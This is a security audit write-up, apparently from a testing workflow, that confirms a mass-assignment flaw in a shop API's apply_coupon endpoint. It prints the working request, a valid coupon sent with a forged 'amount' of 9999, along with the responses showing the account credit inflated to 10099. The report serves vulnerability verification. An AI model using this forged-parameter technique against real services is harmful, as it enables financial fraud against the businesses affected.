# H13 Audit — mass-assignment on apply_coupon

**Hypothesis**: POST `/workshop/api/shop/apply_coupon` accepts a client-controlled `amount` field and adds that value to `available_credit` instead of using the server-side coupon amount after Mongo lookup, allowing arbitrary credit inflation.

**Auditor method**: Independent reproduction (no verifier evidence consulted). Fresh user account; own payload and success criterion.

## Success criterion (auditor-defined)

1. Establish baseline `available_credit` for a new user (expected seed credit = 100).
2. Apply a **real** seeded coupon (`TRAC075`, server amount = **75**) while sending a **different** client `amount` (9999).
3. Confirm vulnerability if resulting credit is **100 + 9999 = 10099**, not **100 + 75 = 175**.

## Setup

```bash
# Signup + login (unique email/number)
POST /identity/api/auth/signup
POST /identity/api/auth/login
# user: auditor_h13_1785771212@test.com
```

## Baseline

```http
GET /workshop/api/shop/products
Authorization: Bearer <token>
```

Response (excerpt):

```json
{"credit":100.0,"count":2,...}
```

Dashboard also reported `available_credit: 100.0`.

## Exploit request (independent payload)

```http
POST /workshop/api/shop/apply_coupon
Authorization: Bearer <token>
Content-Type: application/json

{"coupon_code":"TRAC075","amount":9999}
```

Response:

```json
{"credit":10099.0,"message":"Coupon successfully applied!"}
```

HTTP status: **200**

## Post-condition verification

```http
GET /workshop/api/shop/products
Authorization: Bearer <token>
```

```json
{"credit":10099.0,...}
```

```http
GET /identity/api/v2/user/dashboard
Authorization: Bearer <token>
```

```json
{"available_credit":10099.0,"email":"auditor_h13_1785771212@test.com",...}
```

## Analysis

| Expected if server used Mongo coupon amount | Observed |
|---------------------------------------------|----------|
| 100 + 75 = **175** | 100 + 9999 = **10099** |

The client-supplied `amount` was credited in full. The coupon code was validated against Mongo (invalid codes fail; `amount` alone without a valid code is not enough — earlier probe without a valid flow returned validation errors for missing `amount`, and invalid codes are rejected), but the **monetary value** applied comes from the request body, not from the looked-up coupon document.

Supporting source (independent read of workshop shop view, not used as sole proof):

- `CouponSerializer` requires both `coupon_code` and `amount` from the client.
- After Mongo `Coupon.objects...get(coupon_code=...)`, credit update uses `coupon_request_body["amount"]` rather than the `coupon` object's amount field.

## Verdict

**audited-confirmed** — live reproduction: forged client `amount` on a valid coupon inflated credit by 9999 instead of the coupon's server-side value of 75.
